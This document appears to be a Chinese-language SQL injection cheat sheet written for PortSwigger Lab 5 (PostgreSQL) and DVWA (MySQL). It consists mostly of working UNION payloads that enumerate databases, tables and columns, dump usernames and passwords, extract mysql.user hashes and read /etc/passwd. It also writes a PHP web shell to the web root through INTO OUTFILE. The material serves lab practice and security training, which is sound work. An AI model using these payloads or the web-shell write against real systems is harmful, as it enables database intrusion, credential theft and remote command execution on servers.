# SQL 注入速查 · PostgreSQL 版（PortSwigger Lab 5 同款）

> 用途：当你打的是 PostgreSQL（Lab 5 就是）时，查库 / 查表 / 查列 / 查数据的 payload。
> 文末附 MySQL（DVWA）写法的对照，别再把两套函数混着写。

---

## 一句话：PG 和 MySQL 的差别

| 你要干嘛 | PostgreSQL | MySQL / MariaDB |
|---|---|---|
| 当前库 | `current_database()` | `database()` |
| 版本 | `version()` | `@@version` / `version()` |
| 当前用户 | `current_user` | `user()` / `current_user()` |
| 多行拼一行 | `string_agg(col, ',')` | `group_concat(col)` |
| 字符串拼接 | `a \|\| ':' \|\| b` 或 `concat(a,':',b)` | `concat(a,':',b)` |
| 列名取十六进制/字符 | `chr(58)` | `0x3a` |
| 注释 | `--`（到行尾，**必须换行或到语句结尾**）；`/* */` | `-- `（**必须跟空格**）；`#`；`/* */` |
| 占位表 | 不需要 | 不需要 |
| 分页 | `LIMIT n OFFSET m` | `LIMIT m,n` |

> `#` 在 PostgreSQL 里不是注释。
> `dual` 是 Oracle 的，PG 和 MySQL 都不需要。

---

## 0. 前置：判列数 / 找回显位（PG 一样）

```sql
' ORDER BY 2-- -                 -- 递增，报错的前一个数字就是列数
' UNION SELECT NULL,NULL-- -     -- NULL 个数 = 列数
```

Lab 5：列数 = 2，两列都是文本。测试：

```sql
' UNION SELECT 'abc','def'-- -
```

---

## 1. 查库名

```sql
' UNION SELECT current_database(),NULL-- -
```

输出：一个库名（Lab 5 实例里通常是 `pgsql` 一类的名字，以实际返回为准）。

也可以用字符串拼接把两个信息放一行：

```sql
' UNION SELECT current_database(), version()-- -
```

## 2. 查版本 / 当前用户

```sql
' UNION SELECT version(),current_user-- -
```

`version()` 返回形如 `PostgreSQL 15.x (Debian ...) on x86_64...`；
`current_user` 返回形如 `postgres` / `pgsql`。

---

## 2.5 查所有库名（不是只查当前库）

**PostgreSQL**：库名在 `pg_database.datname`（`current_database()` 只给当前库）：

```sql
' UNION SELECT string_agg(datname, ','),NULL FROM pg_database-- -
-- 逐行显示：
' UNION SELECT datname,NULL FROM pg_database-- -
```

注意：PG 的 `information_schema.schemata` 列的是 **schema**（如 public），不是 database；
当前 schema 用 `current_schema()`。

**MySQL**：库名就是 schema 名：

```sql
1' union select 1,group_concat(schema_name) from information_schema.schemata-- -
```

---

## 3. 查表名

PG 默认 schema 是 `public`（不是 `database()`，PG 的库跟 schema 是两层）：

```sql
' UNION SELECT string_agg(table_name, ','),NULL
  FROM information_schema.tables
  WHERE table_schema='public'-- -
```

只要一行（拼成一行看全部）：

```sql
' UNION SELECT string_agg(table_name, ','),NULL FROM information_schema.tables WHERE table_schema='public'-- -
```

预期会看到 `products,users` 之类。

也可以用 PG 自己的目录表：

```sql
' UNION SELECT string_agg(tablename, ','),NULL FROM pg_tables WHERE schemaname='public'-- -
```

## 4. 查列名

```sql
' UNION SELECT string_agg(column_name, ','),NULL
  FROM information_schema.columns
  WHERE table_schema='public' AND table_name='users'-- -
```

预期：`id,username,password`。

**注意**：PG 里**必须同时限 schema 和 table**，否则别的 schema 里同名表（比如 system 的）的列也会混进来。
PG 的列名不加引号会被折叠成小写（`table_name='users'` 对；`'USERS'` 找不到）。

## 5. 查数据

```sql
' UNION SELECT string_agg(username || ':' || password, ','),NULL FROM users-- -
```

预期：`administrator:<密码>,wiener:<密码>,carlos:<密码>`。

**类型不对要先转成文本**（PG 的 UNION 类型检查比 MySQL 严）：

```sql
' UNION SELECT string_agg(id::text || ':' || username, ','),NULL FROM users-- -
```

`::text` 是 PG 的强制类型转换。

---

## 6. Lab 5 的过关 payload

Lab 5：查询返回 2 列、两列都是文本。直接取：

```sql
' UNION SELECT username, password FROM users-- -
```

地址栏编码版（单引号要 `%27`，空格 `%20`）：

```
Gifts%27%20UNION%20SELECT%20username,password%20FROM%20users--%20-
```

拿到 administrator 的密码后，在 Lab 的登录页用 `administrator` / 该密码登录 → Solved。

---

## 7. 报错排查（PG 常见）

| 报错/现象 | 原因 |
|---|---|
| `function database() does not exist` | PG 没有 `database()`，用 `current_database()` |
| `column "abc" does not exist` | 字符串忘加引号 |
| `each UNION query must have the same number of columns` | 列数不等 |
| `UNION types ... cannot be matched` | 类型不兼容，加 `::text` |
| `syntax error at or near "#"` | PG 不认 `#` 注释，用 `--` |
| 500 但看不出哪儿错 | 先把有疑问的部分全换成 `NULL`，一段段换回 |

---

## 附：MySQL（DVWA）写法对照（已实测）

```sql
1' union select 1,database()-- -
1' union select 1,@@version-- -
1' union select 1,group_concat(table_name) from information_schema.tables where table_schema=database()-- -
1' union select 1,group_concat(column_name) from information_schema.columns where table_schema=database() and table_name='users'-- -
1' union select 1,group_concat(user,0x3a,password) from users-- -
```

MySQL 实测输出：库 `dvwa`、版本 `11.8.3-MariaDB-1+b1 from Debian`、表 `users,guestbook`、5 个账号 MD5（admin 与 smithy 相同）。

---

# MySQL 跨库查询常用 payload

MySQL 的一个连接里可以**跨库查**：`库名.表名`，`information_schema` 也覆盖当前用户能看到的所有库。
（`information_schema` 里只显示当前用户**有权限**的库。）

## 1. 列出所有库

```sql
1' union select 1,group_concat(schema_name) from information_schema.schemata-- -
-- 常见结果：information_schema,performance_schema,mysql,dvwa,sys
```

## 2. 查指定库里的表（跨库）

```sql
1' union select 1,group_concat(table_name) from information_schema.tables where table_schema='mysql'-- -
1' union select 1,group_concat(table_name) from information_schema.tables where table_schema='其它库名'-- -
```

## 3. 查指定库、指定表的列

```sql
1' union select 1,group_concat(column_name) from information_schema.columns
   where table_schema='mysql' and table_name='user'-- -
```

## 4. 直接跨库读数据

```sql
1' union select 1,group_concat(user,0x3a,authentication_string) from mysql.user-- -
1' union select 1,group_concat(username,0x3a,password) from 其它库名.users-- -
```

- 系统库 `mysql` 里有 `user` 表（MySQL 8 / MariaDB 列名不同：`authentication_string`（MySQL 5.7+）或 `Password`（老版本/MariaDB））。
- 表名是关键字时加反引号：`` `user` ``。
- 用户没权限的库看不到；`mysql.user` 还要求相应权限。

## 5. 一次查一堆环境信息（都是函数，可直接放进 UNION 列）

```sql
1' union select 1,database()-- -                 -- 当前库
1' union select 1,@@version-- -                  -- 版本
1' union select 1,@@datadir-- -                  -- 数据目录
1' union select 1,@@version_compile_os-- -       -- 操作系统
1' union select 1,@@hostname-- -                 -- 主机名
1' union select 1,user()-- -                     -- 当前连接用户
1' union select 1,current_user()-- -             -- 当前认证用户
```

## 6. 文件读写（需要 FILE 权限；受 `secure_file_priv` 限制）

```sql
1' union select 1,load_file('/etc/passwd')-- -                         -- 读文件
1' union select 1,'<?php system($_GET[c]); ?>' into outfile '/var/www/html/shell.php'-- -   -- 写 shell（需可写目录）
```

- `into outfile` 不能覆盖已有文件；`into dumpfile` 可写二进制但只能单行。
- `secure_file_priv` 为 `NULL` 时读写都被禁；为某目录时只能在该目录操作。
- `load_file` 的输出如果很长/含二进制，塞进一列会显示不全——用 `hex(load_file(...))`。

## 7. 盲注场景里配合跨库的小技巧

```sql
-- 逐行看：用 limit 控制第 n 行
1' union select 1,table_name from information_schema.tables where table_schema='mysql' limit 0,1-- -
-- group_concat 默认 1024 字节截断，可改会话变量（有权限时）
1' union select 1,@@group_concat_max_len-- -
-- 或不用 group_concat，改用 substring 分片
1' union select 1,substr((select group_concat(table_name) from information_schema.tables where table_schema='mysql'),1,50)-- -
```

## 8. 记住一句话

**跨库 = 在表名前加 `库名.`；元数据在 `information_schema`；能看多少取决于当前用户权限。**
`mysql` / `sys` / `performance_schema` 三个系统库是跨库查询的常见第一站。
